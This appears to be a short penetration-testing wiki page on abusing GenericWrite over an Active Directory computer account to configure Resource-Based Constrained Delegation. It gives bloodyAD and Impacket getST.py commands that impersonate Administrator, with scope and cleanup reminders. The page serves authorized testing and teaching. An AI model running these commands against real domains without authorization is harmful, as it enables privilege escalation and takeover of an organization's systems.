# GenericWrite and RBCD

Back to [Privileges and Groups](README.md) | Related: [BloodyAD](../ad/bloodyad.md)

`GenericWrite` over a computer account can allow an attacker to configure Resource-Based Constrained Delegation (RBCD). The controlled account can then impersonate users to the target service.

## Check Write Access

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get writable --detail
```

## Configure RBCD

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add rbcd '<TARGET_COMPUTER>$' '<CONTROLLED_ACCOUNT>$'
```

The controlled account needs an SPN and must be allowed to delegate. In many labs this means creating or controlling a computer account first.

## Request a Service Ticket

```bash
getST.py -spn cifs/<TARGET_HOST> -impersonate Administrator \
  -dc-ip <DC_IP> '<DOMAIN>/<CONTROLLED_ACCOUNT>:<PASSWORD>'
```

Use the ticket only within the authorized scope. Remove the delegation change during cleanup.

## Remove RBCD

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  remove rbcd '<TARGET_COMPUTER>$'
```
